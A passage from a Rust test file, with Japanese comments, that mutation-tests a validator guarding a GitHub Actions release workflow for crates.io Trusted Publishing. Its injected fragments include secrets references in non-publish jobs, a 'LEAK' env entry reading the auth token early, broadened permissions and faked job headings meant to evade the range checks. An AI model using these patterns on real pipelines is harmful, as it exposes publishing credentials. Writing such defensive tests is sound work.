        }
        // 後続ジョブは publish の範囲に入らず、publish 本文は実ファイルと同じ。
        let Jobs {
            package,
            build,
            verify,
            publish,
        } = jobs(&m).expect(label);
        assert!(!publish.contains("later:"), "{label}");
        assert_eq!(publish.trim_end(), base_publish.trim_end(), "{label}");
        assert_eq!(verify, base_verify, "{label}");
        assert_eq!(build, base_build, "{label}");
        assert_eq!(package, base_package, "{label}");
        assert!(check_job_level_keys("publish", &publish).is_ok(), "{label}");
    }
}

#[test]
fn later_job_secrets_and_token_references_are_rejected_with_reason() {
    let src = read_release_workflow();
    let steps = "    runs-on: ubuntu-latest\n    steps:\n      - run: echo hi\n";
    let secret_step = |expr: &str| format!("  later:\n{steps}        env:\n          V: {expr}\n");
    let job_env = "  later:\n    runs-on: ubuntu-latest\n    env:\n      CARGO_REGISTRY_TOKEN: x\n    steps:\n      - run: echo hi\n".to_string();
    let step_env = format!("  later:\n{steps}        env:\n          CARGO_REGISTRY_TOKEN: x\n");
    for (label, frag, reason) in [
        (
            "ジョブ直下の env",
            job_env,
            "`CARGO_REGISTRY_TOKEN` がワークフロー直下またはジョブ直下にある",
        ),
        (
            "ステップ env のトークン定義",
            step_env,
            "publish ジョブ以外に `cargo_registry_token` がある",
        ),
        (
            "secrets: inherit",
            "  later:\n    uses: o/r/.github/workflows/x.yml@v1\n    secrets: inherit\n"
                .to_string(),
            "publish ジョブ以外に `secrets` がある",
        ),
        (
            "secrets[...]",
            secret_step("${{ secrets['X'] }}"),
            "publish ジョブ以外に `secrets` がある",
        ),
        (
            "toJSON(secrets)",
            secret_step("${{ toJSON(secrets) }}"),
            "publish ジョブ以外に `secrets` がある",
        ),
    ] {
        let m = insert_at_job_end(&src, "publish", &frag);
        let err = check_all(&m).expect_err(label);
        assert!(err.contains(reason), "{label}: 別の理由で拒否された: {err}");
    }
}

#[test]
fn publish_range_requires_single_heading_and_canonical_terminator() {
    let src = read_release_workflow();
    // 見出しの欠落・重複。どの経路でも件数を理由に拒否する。
    let missing = src.replacen("\n  publish:", "\n  publish-renamed:", 1);
    let dup = insert_at_job_end(&src, "publish", "  publish:\n    runs-on: ubuntu-latest\n");
    for (m, want) in [(&missing, "（0 件）"), (&dup, "（2 件）")] {
        let errs = [
            job_range(m, "publish").expect_err("job_range"),
            jobs(m).expect_err("jobs"),
            check_publish_pinned_uses(m).expect_err("pinned"),
            check_token_secret_only_in_publish(m).expect_err("secret"),
            check_all(m).expect_err("all"),
        ];
        for e in errs {
            assert!(e.contains("ちょうど 1 件でない") && e.contains(want), "{e}");
        }
    }
    // 終端の行が正規のジョブ見出しでない（範囲を黙って縮めず Err にする）。
    for (label, line, reason) in [
        ("許可リスト外のカラム 0 のキー", "foo:\n", ERR_NOT_TOP_KEY),
        ("インデント 1 のキー", " later:\n", ERR_NOT_JOB_HEADING),
        ("引用符付きキー", "  \"later\":\n", ERR_NOT_JOB_HEADING),
        ("複合キー", "  ? later\n", ERR_NOT_JOB_HEADING),
        ("キー後の空白", "  later :\n", ERR_NOT_JOB_HEADING),
        ("キーの無い行", "  - later\n", ERR_NOT_JOB_HEADING),
        ("タブ始まり", "\tlater:\n", ERR_NOT_TOP_KEY),
        (
            "値の付く見出し（エイリアス）",
            "  later: *x\n",
            ERR_NOT_JOB_HEADING,
        ),
        (
            "値の付く見出し（flow mapping）",
            "  later: {}\n",
            ERR_NOT_JOB_HEADING,
        ),
        ("引用符が閉じない値", "  later: y\"\n", ERR_NOT_JOB_HEADING),
        ("コロンの直後に値", "  later:y\"\n", ERR_NOT_JOB_HEADING),
    ] {
        let m = insert_at_job_end(
            &src,
            "publish",
            &format!("{line}    runs-on: ubuntu-latest\n"),
        );
        let errs = [
            job_range(&m, "publish").expect_err("job_range"),
            jobs(&m).expect_err("jobs"),
            check_publish_pinned_uses(&m).expect_err("pinned"),
            check_token_secret_only_in_publish(&m).expect_err("secret"),
            check_all(&m).expect_err("all"),
        ];
        for e in errs {
            assert!(e.contains(reason), "{label}: {e}");
        }
    }
}

#[test]
fn comment_lines_in_publish_are_rejected_but_comments_between_jobs_are_outside() {
    let src = read_release_workflow();
    let anchor = "      - name: \"publish: cargo publish と公開物のダイジェストの事後照合\"\n";
    // publish の途中のインデント 2 以下のコメント。生テキストでは固有の文言で Err（範囲が縮んで
    // 残りが検査から漏れる・外側扱いになることはない）、コメント除去後は縮まず検査される。
    for line in [
        "# early end\n",
        "  # early end\n",
        "# a\n    # b\n\n  # c\n",
    ] {
        let m = replace_last(&src, anchor, &format!("{line}{anchor}"));
        let e = check_token_secret_only_in_publish(&m).expect_err(line);
        assert!(e.contains(ERR_COMMENT_IN_JOB), "{line:?}: {e}");
        assert!(check_publish_pinned_uses(&m).is_ok(), "{line:?}");
        assert!(check_all(&m).is_err(), "{line:?}");
    }
    // インデント 4 以上のコメントは publish の内側で、範囲を縮めない。
    let m = replace_last(&src, anchor, &format!("    # c\n{anchor}"));
    assert!(check_token_secret_only_in_publish(&m).is_ok());
    // 後続ジョブの直前・本文末のコメントは外側（カラム 0・インデント 2 の両方）で、check_all が通る。
    let later = whole_file_compatible_jobs("later").remove(0).1;
    for comment in [
        "# end of file\n",
        "  # cleanup job\n",
        "# a\n\n  # b\n    # c\n",
    ] {
        for (label, m) in [
            (
                "後続ジョブの前",
                insert_at_job_end(&src, "publish", &format!("{comment}{later}")),
            ),
            ("本文末", insert_at_job_end(&src, "publish", comment)),
        ] {
            if let Err(e) = check_all_without_pinned_text(&m) {
                panic!("{label} {comment:?}: {e}");
            }
            // publish の範囲は実ファイルと同じで、末尾のコメントを含まない。
            let (s, e) = job_range(&m, "publish").expect(label);
            let (s0, e0) = job_range(&src, "publish").expect("実ファイル");
            assert_eq!(m[s..e].trim_end(), src[s0..e0].trim_end(), "{label}");
        }
    }
    // 外側のコメントは secrets 検査の対象で、内容次第で拒否する。
    for (comment, reason) in [
        (
            "  # ${{ secrets.X }}\n",
            "publish ジョブ以外に `secrets` がある",
        ),
        (
            "# CARGO_REGISTRY_TOKEN\n",
            "publish ジョブ以外に `cargo_registry_token` がある",
        ),
    ] {
        for m in [
            insert_at_job_end(&src, "publish", &format!("{comment}{later}")),
            insert_at_job_end(&src, "publish", comment),
        ] {
            let e = check_all(&m).expect_err(comment);
            assert!(e.contains(reason), "{comment:?}: {e}");
        }
    }
}

#[test]
fn faked_heading_in_multiline_scalar_is_rejected_for_verify_and_publish() {
    let src = read_release_workflow();
    // 複数行の引用符スカラーの内側に、見出しに見える行（`  later: y"`）を置く。値と引用符が
    // 続くため正規の見出しにならず、範囲が縮んで後続の `continue-on-error` が外側へ
    // 逃げることなく Err になる。
    let frag = "      - name: \"x\n  later: y\"\n    continue-on-error: true\n";
    let in_verify = insert_at_job_end(&src, "verify", frag);
    let in_publish = insert_at_job_end(&src, "publish", frag);
    assert_ne!(in_verify, src);
    for e in [
        job_range(&in_verify, "verify").expect_err("verify"),
        jobs(&in_verify).expect_err("jobs verify"),
        check_all(&in_verify).expect_err("all verify"),
        job_range(&in_publish, "publish").expect_err("publish"),
        jobs(&in_publish).expect_err("jobs publish"),
        check_publish_pinned_uses(&in_publish).expect_err("pinned"),
        check_token_secret_only_in_publish(&in_publish).expect_err("secret"),
        check_all(&in_publish).expect_err("all publish"),
    ] {
        assert!(e.contains(ERR_NOT_JOB_HEADING), "{e}");
    }
}

#[test]
fn job_heading_line_itself_must_be_exact() {
    let src = read_release_workflow();
    // 見出し行に値が付く（`  publish: &job`・`  verify: {}`）と、開始側でも Err。
    let m = src.replacen("\n  publish:\n", "\n  publish: &job\n", 1);
    assert_ne!(m, src);
    for e in [
        job_range(&m, "publish").expect_err("job_range"),
        check_publish_pinned_uses(&m).expect_err("pinned"),
        check_token_secret_only_in_publish(&m).expect_err("secret"),
    ] {
        assert!(e.contains(ERR_HEADING_LINE), "publish: {e}");
    }
    let m = src.replacen("\n  verify:\n", "\n  verify: {}\n", 1);
    assert_ne!(m, src);
    let e = job_range(&m, "verify").expect_err("job_range");
    assert!(e.contains(ERR_HEADING_LINE), "verify: {e}");
    // 直前の build の範囲は、値の付いた見出しを正規の終端と認めず Err（範囲が曖昧なまま進まない）。
    let e = job_range(&m, "build").expect_err("build の終端");
    assert!(e.contains(ERR_NOT_JOB_HEADING), "build: {e}");
    // build の見出しに値が付いた場合も同じ（直前の package の範囲が Err）。
    let mb = src.replacen("\n  build:\n", "\n  build: {}\n", 1);
    assert_ne!(mb, src);
    let e = job_range(&mb, "build").expect_err("build の job_range");
    assert!(e.contains(ERR_HEADING_LINE), "build: {e}");
    let e = job_range(&mb, "package").expect_err("package の終端");
    assert!(e.contains(ERR_NOT_JOB_HEADING), "package: {e}");
    for e in [jobs(&m).expect_err("jobs"), check_all(&m).expect_err("all")] {
        assert!(
            e.contains(ERR_HEADING_LINE) || e.contains(ERR_NOT_JOB_HEADING),
            "verify: {e}"
        );
    }
    let m = src.replacen("\n  package:\n", "\n  package: {}\n", 1);
    assert_ne!(m, src);
    for e in [
        job_range(&m, "package").expect_err("job_range"),
        jobs(&m).expect_err("jobs"),
        check_all(&m).expect_err("all"),
    ] {
        assert!(e.contains(ERR_HEADING_LINE), "package: {e}");
    }
    // 行末の空白は許す。
    assert!(is_job_heading("  later:  \r\n"));
    for bad in [
        "  later: y\"",
        "  later:y\"",
        "  b: *x",
        "  later: {}",
        "  later: # c",
    ] {
        assert!(!is_job_heading(bad), "{bad}");
    }
}

#[test]
fn middle_job_is_excluded_from_verify_range() {
    let src = read_release_workflow();
    let Jobs {
        package: base_package,
        build: base_build,
        verify: base_verify,
        publish: base_publish,
    } = jobs(&src).expect("実ファイルの範囲");
    // 範囲の決め方だけを検証する。(b) は範囲の検証専用で、実ファイルでは #3926 の契約が拒否する。
    // 間のジョブは package と build の間・build と verify の間・verify と publish の間のすべてへ置く
    // （イシュー #3943・codex round 8 の P1）。
    for after in ["package", "build", "verify"] {
        for (label, frag) in whole_file_compatible_jobs("middle")
            .into_iter()
            .chain(range_only_jobs("middle"))
        {
            let m = insert_at_job_end(&src, after, &frag);
            assert_ne!(m, src, "{after} {label}");
            if let Err(e) = check_all_without_pinned_text(&m) {
                panic!("{after} {label}: {e}");
            }
            // 間のジョブはどのジョブの範囲にも入らず、本文は実ファイルと同じ。
            let Jobs {
                package,
                build,
                verify,
                publish,
            } = jobs(&m).expect(label);
            for job in [&package, &build, &verify, &publish] {
                assert!(!job.contains("middle:"), "{after} {label}");
            }
            assert_eq!(
                package.trim_end(),
                base_package.trim_end(),
                "{after} {label}"
            );
            assert_eq!(build.trim_end(), base_build.trim_end(), "{after} {label}");
            assert_eq!(verify.trim_end(), base_verify.trim_end(), "{after} {label}");
            assert_eq!(publish, base_publish, "{after} {label}");
            let before = match after {
                "package" => &package,
                "build" => &build,
                _ => &verify,
            };
            assert!(
                check_job_level_keys(after, before).is_ok(),
                "{after} {label}"
            );
        }
    }
}

#[test]
fn middle_job_secrets_and_token_references_are_rejected_with_reason() {
    let src = read_release_workflow();
    let steps = "    runs-on: ubuntu-latest\n    steps:\n      - run: echo hi\n";
    let secret_step = |expr: &str| format!("  middle:\n{steps}        env:\n          V: {expr}\n");
    let job_env = "  middle:\n    runs-on: ubuntu-latest\n    env:\n      CARGO_REGISTRY_TOKEN: x\n    steps:\n      - run: echo hi\n".to_string();
    let step_env = format!("  middle:\n{steps}        env:\n          CARGO_REGISTRY_TOKEN: x\n");
    for (label, frag, reason) in [
        (
            "ジョブ直下の env",
            job_env,
            "`CARGO_REGISTRY_TOKEN` がワークフロー直下またはジョブ直下にある",
        ),
        (
            "ステップ env のトークン定義",
            step_env,
            "publish ジョブ以外に `cargo_registry_token` がある",
        ),
        (
            "secrets: inherit",
            "  middle:\n    uses: o/r/.github/workflows/x.yml@v1\n    secrets: inherit\n"
                .to_string(),
            "publish ジョブ以外に `secrets` がある",
        ),
        (
            "secrets[...]",
            secret_step("${{ secrets['X'] }}"),
            "publish ジョブ以外に `secrets` がある",
        ),
        (
            "toJSON(secrets)",
            secret_step("${{ toJSON(secrets) }}"),
            "publish ジョブ以外に `secrets` がある",
        ),
    ] {
        let m = insert_at_job_end(&src, "verify", &frag);
        let err = check_all(&m).expect_err(label);
        assert!(err.contains(reason), "{label}: 別の理由で拒否された: {err}");
    }
}

#[test]
fn verify_range_requires_single_heading_and_canonical_terminator() {
    let src = read_release_workflow();
    // 見出しの欠落・重複。
    let missing = src.replacen("\n  verify:", "\n  verify-renamed:", 1);
    let dup = insert_at_job_end(&src, "verify", "  verify:\n    runs-on: ubuntu-latest\n");
    for (m, want) in [(&missing, "（0 件）"), (&dup, "（2 件）")] {
        for e in [
            job_range(m, "verify").expect_err("job_range"),
            jobs(m).expect_err("jobs"),
            check_all(m).expect_err("all"),
        ] {
            assert!(e.contains("ちょうど 1 件でない") && e.contains(want), "{e}");
        }
    }
    // verify の終端の行（publish の直前）が正規のジョブ見出しでない。
    for (label, line, reason) in [
        ("許可リスト外のカラム 0 のキー", "foo:\n", ERR_NOT_TOP_KEY),
        ("インデント 1 のキー", " middle:\n", ERR_NOT_JOB_HEADING),
        ("引用符付きキー", "  \"middle\":\n", ERR_NOT_JOB_HEADING),
        ("複合キー", "  ? middle\n", ERR_NOT_JOB_HEADING),
        ("タブ始まり", "\tmiddle:\n", ERR_NOT_TOP_KEY),
        ("値の付く見出し", "  middle: *x\n", ERR_NOT_JOB_HEADING),
        ("引用符が閉じない値", "  middle: y\"\n", ERR_NOT_JOB_HEADING),
    ] {
        let m = insert_at_job_end(
            &src,
            "verify",
            &format!("{line}    runs-on: ubuntu-latest\n"),
        );
        for e in [
            job_range(&m, "verify").expect_err("job_range"),
            jobs(&m).expect_err("jobs"),
            check_all(&m).expect_err("all"),
        ] {
            assert!(e.contains(reason), "{label}: {e}");
        }
    }
}

#[test]
fn verify_range_does_not_overlap_publish_and_must_precede_it() {
    let src = read_release_workflow();
    let Jobs {
        package,
        build,
        verify,
        publish,
    } = jobs(&src).expect("実ファイルの範囲");
    for (name, job) in [
        ("package", &package),
        ("build", &build),
        ("verify", &verify),
        ("publish", &publish),
    ] {
        for other in JOB_ORDER.iter().filter(|j| **j != name) {
            assert!(!job.contains(&format!("\n  {other}:")), "{name} に {other}");
        }
    }
    // 順序が違えば Err（範囲の取り違えで前のジョブが後ろのジョブを飲み込まない）。
    for swapped in [
        "jobs:\n  package:\n    z: 0\n\n  build:\n    w: 3\n\n  publish:\n    x: 1\n\n  verify:\n    y: 2\n",
        "jobs:\n  verify:\n    y: 2\n\n  package:\n    z: 0\n\n  build:\n    w: 3\n\n  publish:\n    x: 1\n",
        "jobs:\n  verify:\n    y: 2\n\n  publish:\n    x: 1\n\n  package:\n    z: 0\n\n  build:\n    w: 3\n",
        "jobs:\n  package:\n    z: 0\n\n  verify:\n    y: 2\n\n  build:\n    w: 3\n\n  publish:\n    x: 1\n",
        "jobs:\n  build:\n    w: 3\n\n  package:\n    z: 0\n\n  verify:\n    y: 2\n\n  publish:\n    x: 1\n",
    ] {
        let e = jobs(swapped).expect_err("逆順");
        assert!(e.contains("package → build → verify → publish の順"), "{e}");
    }
    // package・build が無ければ Err。
    let e = jobs("jobs:\n  build:\n    w: 3\n\n  verify:\n    y: 2\n\n  publish:\n    x: 1\n")
        .expect_err("package なし");
    assert!(e.contains("`  package:`"), "{e}");
    let e = jobs("jobs:\n  package:\n    z: 0\n\n  verify:\n    y: 2\n\n  publish:\n    x: 1\n")
        .expect_err("build なし");
    assert!(e.contains("`  build:`"), "{e}");
}

#[test]
fn comment_lines_do_not_hide_verify_job_level_keys() {
    let src = read_release_workflow();
    // verify の末尾へジョブ直下の continue-on-error を足す。直前のコメント行（カラム 0・
    // インデント 2）で範囲が縮んで検査から漏れることはない（コメント除去後に範囲を決める）。
    for comment in ["", "# c\n", "  # c\n"] {
        let m = insert_at_job_end(
            &src,
            "verify",
            &format!("{comment}    continue-on-error: true\n"),
        );
        assert_ne!(m, src);
        let e = check_all(&m).expect_err(comment);
        assert!(
            e.contains("`verify` のジョブ直下に `continue-on-error` がある"),
            "{comment:?}: {e}"
        );
    }
}

/// `jobs:` の前にある `permissions:` ブロック（実ファイルでは `jobs:` の前）を末尾へ移す。
fn move_permissions_to_end(src: &str) -> String {
    let block = "permissions:\n  contents: read\n\n";
    assert_eq!(src.matches(block).count(), 1);
    format!(
        "{}\n{}",
        src.replacen(block, "", 1).trim_end(),
        block.trim_end()
    ) + "\n"
}

#[test]
fn job_range_ends_at_allowed_top_level_key() {
    let text = "jobs:\n  a:\n    x: 1\n\nenv:\n  A: b\n";
    let (s, e) = job_range(text, "a").expect("a の範囲");
    assert_eq!(&text[s..e], "  a:\n    x: 1\n\n");
    // コメントを読み飛ばした後ろでも同じ条件で、最初のコメント行の先頭が終端になる。
    let text = "jobs:\n  a:\n    x: 1\n# c\n  # d\npermissions:\n  contents: read\n";
    let (s, e) = job_range(text, "a").expect("コメント越し");
    assert_eq!(&text[s..e], "  a:\n    x: 1\n");
    for key in WORKFLOW_TOP_LEVEL_KEYS {
        assert!(is_workflow_top_level_key(&format!("{key}:\n")), "{key}");
        assert!(is_workflow_top_level_key(&format!("{key}:  \r\n")), "{key}");
    }
    for bad in [
        "jobs:", "foo:", "env: {}", "env: x", "env: # c", "\"env\":", "'env':", " env:", "Env:",
        "env :",
    ] {
        assert!(!is_workflow_top_level_key(bad), "{bad}");
    }
}

#[test]
fn trailing_top_level_blocks_are_outside_the_job_range() {
    let src = read_release_workflow();
    let Jobs {
        package: base_package,
        build: base_build,
        verify: base_verify,
        publish: base_publish,
    } = jobs(&src).expect("実ファイルの範囲");
    // `jobs:` の前にある `permissions:` ブロックを末尾へ移しても、check_all が通り
    // verify / publish の本文は変わらない（コメントを挟んでも同じ）。
    let moved = move_permissions_to_end(&src);
    assert_ne!(moved, src);
    let with_comment = moved.replacen("\npermissions:\n", "\n# end\n  # blocks\npermissions:\n", 1);
    assert_ne!(with_comment, moved);
    for m in [&moved, &with_comment] {
        if let Err(e) = check_all_without_pinned_text(m) {
            panic!("{e}");
        }
        let Jobs {
            package,
            build,
            verify,
            publish,
        } = jobs(m).expect("範囲");
        assert_eq!(package.trim_end(), base_package.trim_end());
        assert_eq!(build.trim_end(), base_build.trim_end());
        assert_eq!(verify.trim_end(), base_verify.trim_end());
        assert_eq!(publish.trim_end(), base_publish.trim_end());
    }
}

#[test]
fn trailing_env_block_with_secrets_or_token_is_rejected_with_reason() {
    let src = read_release_workflow();
    let moved = move_permissions_to_end(&src);
    for (label, body, reason) in [
        (
            "secrets 式",
            "env:\n  X: ${{ secrets.X }}\n",
            "publish ジョブ以外に `secrets` がある",
        ),
        (
            "トークン名",
            "env:\n  CARGO_REGISTRY_TOKEN: x\n",
            "publish ジョブ以外に `cargo_registry_token` がある",
        ),
    ] {
        let m = format!("{}\n{body}", moved.trim_end());
        let e = check_token_secret_only_in_publish(&m).expect_err(label);
        assert!(e.contains(reason), "{label}: {e}");
        // check_all も拒否する（トークン名はジョブ直下 env の検査が先に拒否し得る）。
        assert!(check_all(&m).is_err(), "{label}");
    }
    // secrets 式は check_all でも同じ理由で拒否される。
    let m = format!("{}\nenv:\n  X: ${{{{ secrets.X }}}}\n", moved.trim_end());
    let e = check_all(&m).expect_err("secrets");
    assert!(e.contains("publish ジョブ以外に `secrets` がある"), "{e}");
}

#[test]
fn trailing_non_allowed_top_level_lines_are_rejected() {
    let src = read_release_workflow();
    for (label, line, reason) in [
        ("許可リスト外のキー", "foo:\n", ERR_NOT_TOP_KEY),
        ("値付き", "env: {}\n", ERR_NOT_TOP_KEY),
        ("コメント付き", "env: # c\n", ERR_NOT_TOP_KEY),
        ("引用符付き", "\"env\":\n", ERR_NOT_TOP_KEY),
        ("jobs: の再出現", "jobs:\n", ERR_JOBS_KEY),
    ] {
        for name in ["publish", "verify"] {
            let m = insert_at_job_end(&src, name, line);
            let e = job_range(&m, name).expect_err(label);
            assert!(e.contains(reason), "{name} {label}: {e}");
            assert!(check_all(&m).is_err(), "{name} {label}");
        }
        let e = check_token_secret_only_in_publish(&insert_at_job_end(&src, "publish", line))
            .expect_err(label);
        assert!(e.contains(reason), "{label}: {e}");
    }
    // コメントを読み飛ばした後の行にも同じ条件を使う。
    let m = insert_at_job_end(&src, "publish", "# c\nfoo:\n");
    let e = check_token_secret_only_in_publish(&m).expect_err("コメント後");
    assert!(
        e.contains(ERR_NOT_TOP_KEY) && e.contains("直前にコメント行"),
        "{e}"
    );
}

#[test]
fn top_level_key_inside_publish_puts_the_rest_outside() {
    let src = read_release_workflow();
    // publish の途中（トークンを使うステップの手前）にカラム 0 の `env:` を置く。範囲はそこで
    // 終わり、後ろのトークン参照は外側として固有の文言で拒否される。
    let anchor = "      - name: \"publish: cargo publish と公開物のダイジェストの事後照合\"\n";
    let m = replace_last(&src, anchor, &format!("env:\n  X: y\n{anchor}"));
    let e = check_token_secret_only_in_publish(&m).expect_err("途中の env");
    assert!(
        e.contains("publish ジョブ以外に `secrets` がある")
            || e.contains("publish ジョブ以外に `cargo_registry_token` がある"),
        "{e}"
    );
    assert!(check_all(&m).is_err());
    // 範囲はそこで終わる（後ろのステップを publish の一部として黙って検査しない）。
    let (s, e) = job_range(&m, "publish").expect("範囲");
    assert!(!m[s..e].contains("env:\n  X: y"));
    assert!(m[e..].starts_with("env:\n  X: y\n"));
}

#[test]
fn same_name_keys_outside_jobs_are_not_job_headings() {
    let src = read_release_workflow();
    let Jobs {
        package: base_package,
        build: base_build,
        verify: base_verify,
        publish: base_publish,
    } = jobs(&src).expect("実ファイルの範囲");
    // `jobs:` の前後の別ブロックにある `  publish:` / `  verify:` は見出しにならない（値付きと
    // 入れ子の見出し形の両方）。重複とも数えず、別ブロックを起点にもしない。
    for (label, block) in [
        (
            "値付き",
            "env:\n  publish: x\n  verify: x\n  build: x\n  package: x\n",
        ),
        (
            "入れ子の見出し形",
            "defaults:\n  publish:\n    a: b\n  verify:\n    a: b\n  build:\n    a: b\n  package:\n    a: b\n",
        ),
    ] {
        let before = src.replacen("\njobs:\n", &format!("\n{block}\njobs:\n"), 1);
        let after = format!("{}\n\n{block}", src.trim_end());
        for (pos, m) in [("jobs: の前", before), ("jobs: の後", after)] {
            assert_ne!(m, src, "{label} {pos}");
            if let Err(e) = check_all_without_pinned_text(&m) {
                panic!("{label} {pos}: {e}");
            }
            let Jobs { package, build, verify, publish } = jobs(&m).expect("範囲");
            assert_eq!(package.trim_end(), base_package.trim_end(), "{label} {pos}");
            assert_eq!(build.trim_end(), base_build.trim_end(), "{label} {pos}");
            assert_eq!(verify.trim_end(), base_verify.trim_end(), "{label} {pos}");
            assert_eq!(publish.trim_end(), base_publish.trim_end(), "{label} {pos}");
        }
    }
}

#[test]
fn jobs_key_must_appear_exactly_once_and_exactly() {
    let src = read_release_workflow();
    let moved = move_permissions_to_end(&src);
    assert!(check_all_without_pinned_text(&moved).is_ok());
    for (label, m) in [
        // 別ブロックの同名キーを起点にさせない（`jobs:` が無ければ見出しは存在しない）。
        ("欠落", src.replacen("\njobs:\n", "\nnojobs:\n", 1)),
        (
            "重複",
            format!("{}\n\njobs:\n  x:\n    y: 1\n", src.trim_end()),
        ),
        ("値付き", src.replacen("\njobs:\n", "\njobs: {}\n", 1)),
        ("引用符付き", src.replacen("\njobs:\n", "\n\"jobs\":\n", 1)),
        (
            "値付きの 2 件目",
            format!("{}\n\njobs: {{}}\n", moved.trim_end()),
        ),
    ] {
        assert_ne!(m, src, "{label}");
        for e in [
            jobs_block(&m).expect_err("jobs_block"),
            job_range(&m, "publish").expect_err("job_range"),
            jobs(&m).expect_err("jobs"),
            check_token_secret_only_in_publish(&m).expect_err("secret"),
            check_all(&m).expect_err("all"),
        ] {
            assert!(e.contains(ERR_JOBS_KEY), "{label}: {e}");
        }
    }
}

#[test]
fn top_level_key_between_verify_and_publish_puts_publish_outside_jobs() {
    let src = read_release_workflow();
    // verify と publish の間にトップレベルキーを置くと `jobs:` はそこで終わり、publish は
    // `jobs:` の外になる。範囲を黙って広げず「見出しがない」で拒否する。
    for key in ["permissions:\n  contents: read\n", "env:\n  A: b\n"] {
        let m = insert_at_job_end(&src, "verify", key);
        assert_ne!(m, src);
        job_range(&m, "verify").expect("verify の範囲は求まる");
        for e in [
            job_range(&m, "publish").expect_err("job_range"),
            jobs(&m).expect_err("jobs"),
            check_publish_pinned_uses(&m).expect_err("pinned"),
            check_token_secret_only_in_publish(&m).expect_err("secret"),
            check_all(&m).expect_err("all"),
        ] {
            assert!(
                e.contains("`jobs:` 内に `  publish:`") && e.contains("（0 件）"),
                "{key:?}: {e}"
            );
        }
    }
}

#[test]
fn trusted_publishing_token_steps_are_guarded_and_secrets_are_forbidden() {
    let src = read_release_workflow();
    assert!(check_all(&src).is_ok());
    // `secrets` は publish ジョブの内側でも、コメントでも拒否する（イシュー #3943）。
    let token_env = "CARGO_REGISTRY_TOKEN: ${{ steps.auth.outputs.token }}";
    assert!(src.contains(token_env));
    for to in [
        "CARGO_REGISTRY_TOKEN: ${{ secrets.CARGO_REGISTRY_TOKEN }}",
        "CARGO_REGISTRY_TOKEN: ${{ secrets . X }}",
        "CARGO_REGISTRY_TOKEN: ${{ toJSON(secrets) }}",
    ] {
        let m = src.replacen(token_env, to, 1);
        assert!(check_no_secrets_reference(&m).is_err(), "{to}");
        assert!(check_all(&m).is_err(), "{to}");
    }
    let m = src.replacen(AUTH_STEP_NAME_LINE, "      # secrets\n      - name: x\n        run: echo\n\n      - name: \"auth: crates.io Trusted Publishing\"\n", 1);
    assert!(check_all(&m).is_err(), "コメント内の secrets");
    // 認証ステップの出力参照を、guard ステップ（トークンより前）へ置くと拒否する。
    let first = "      - name: \"guard: 承認 SHA（expected_sha）の検証\"\n";
    let m = replace_last(
        &src,
        first,
        &format!("{first}        env:\n          LEAK: ${{{{ steps.auth.outputs.token }}}}\n"),
    );
    assert!(check_all(&m).is_err(), "guard が出力を参照");
    // 認証 action は publish 以外のジョブに置けない（verify 側へ移す・複製する）。
    let action =
        "uses: rust-lang/crates-io-auth-action@3268eb413133e2960fa4ae0e963ca76380c54cd9 # v1.0.6";
    assert!(src.contains(action));
    let m = src.replacen(first, &format!("      - {action}\n{first}"), 1);
    assert!(check_all(&m).is_err(), "verify に認証 action");
    // 認証ステップを承認 SHA の検証より前へ置くと拒否する。
    let m = replace_last(&src, first, &format!("      - {action}\n{first}"));
    assert!(
        check_all(&m).is_err(),
        "publish の guard より前に認証 action"
    );
    // 認証ステップ以降に、出力を参照するステップを足して if を付けても拒否する。
    let m = format!(
        "{}\n      - name: later\n        if: ${{{{ always() }}}}\n        env:\n          T: ${{{{ steps.auth.outputs.token }}}}\n        run: echo\n",
        src.trim_end()
    );
    assert!(check_all(&m).is_err(), "後続ステップが出力を参照");
}

// ---- イシュー #3944: Trusted Publishing の権限・トークン範囲の変異テスト ----

/// 検査関数 `f` が変異後の本文を拒否し、エラー文に `reason` を含むこと。`check_all` も拒否すること。
fn assert_rejected_with(f: fn(&str) -> Result<(), String>, m: &str, reason: &str, label: &str) {
    let e = f(m).expect_err(label);
    assert!(e.contains(reason), "{label}: 理由が違う: {e}");
    assert!(check_all(m).is_err(), "{label}: check_all が通った");
}

const PUBLISH_PERMS: &str = "    permissions:\n      contents: read\n      id-token: write\n";
const TOKEN_ENV: &str = "          CARGO_REGISTRY_TOKEN: ${{ steps.auth.outputs.token }}\n";
/// 公開の実行行（終了コードを保持する `if` の形、codex round 10 の P1）。
const PUBLISH_CMD_LINE: &str =
    "          if timeout --kill-after=30s 600s cargo publish -p \"${RELEASE_CRATE}\" --locked --no-verify; then\n";
const AUTH_USES: &str =
    "uses: rust-lang/crates-io-auth-action@3268eb413133e2960fa4ae0e963ca76380c54cd9 # v1.0.6";

#[test]
fn trusted_publishing_contract_holds_for_real_file() {
    let src = read_release_workflow();
    for (name, r) in [
        ("permissions", check_permissions_scope(&src)),
        ("auth_action", check_auth_action(&src)),
        ("auth_output", check_auth_output_reference(&src)),
        ("publish_command", check_publish_command(&src)),
    ] {
        assert!(r.is_ok(), "{name}: {r:?}");
    }
    assert!(
        src.contains(PUBLISH_PERMS) && src.contains(TOKEN_ENV) && src.contains(PUBLISH_CMD_LINE)
    );
}

#[test]
fn mutation_workflow_level_permissions_are_rejected_with_reason() {
    let src = read_release_workflow();
    let top = "permissions:\n  contents: read\n";
    assert!(src.contains(top));
    for to in [
        "permissions:\n  contents: read\n  id-token: write\n",
        "permissions:\n  contents: write\n",
        "permissions: write-all\n",
        "permissions: read-all\n",
        "permissions:\n  contents: read\n  actions: read\n",
    ] {
        let m = src.replacen(top, to, 1);
        assert_rejected_with(
            check_permissions_scope,
            &m,
            "ワークフロー直下の `permissions`",
            to,
        );
    }
    let m = src.replacen(top, "", 1);
    assert_rejected_with(
        check_permissions_scope,
        &m,
        "ワークフロー直下の `permissions`",
        "欠落",
    );
}

#[test]
fn mutation_id_token_outside_publish_permissions_is_rejected_with_reason() {
    let src = read_release_workflow();
    // verify ジョブへ permissions（write-all・id-token）を足す。
    for frag in [
        "    permissions:\n      id-token: write\n",
        "    permissions: write-all\n",
        "    permissions:\n      contents: read\n",
    ] {
        let m = src.replacen("  verify:\n", &format!("  verify:\n{frag}"), 1);
        assert_ne!(m, src);
        assert_rejected_with(
            check_permissions_scope,
            &m,
            "`verify` に `permissions`",
            frag,
        );
    }
    // 追加のジョブへ id-token を足す。
    let m = insert_at_job_end(
        &src,
        "publish",
        "  extra:\n    runs-on: ubuntu-latest\n    permissions:\n      id-token: write\n    steps:\n      - run: echo\n",
    );
    assert_rejected_with(
        check_permissions_scope,
        &m,
        "`id-token` が publish ジョブの `permissions` 以外",
        "追加ジョブ",
    );
    // publish 内の別の位置（env）へ綴りを置く。
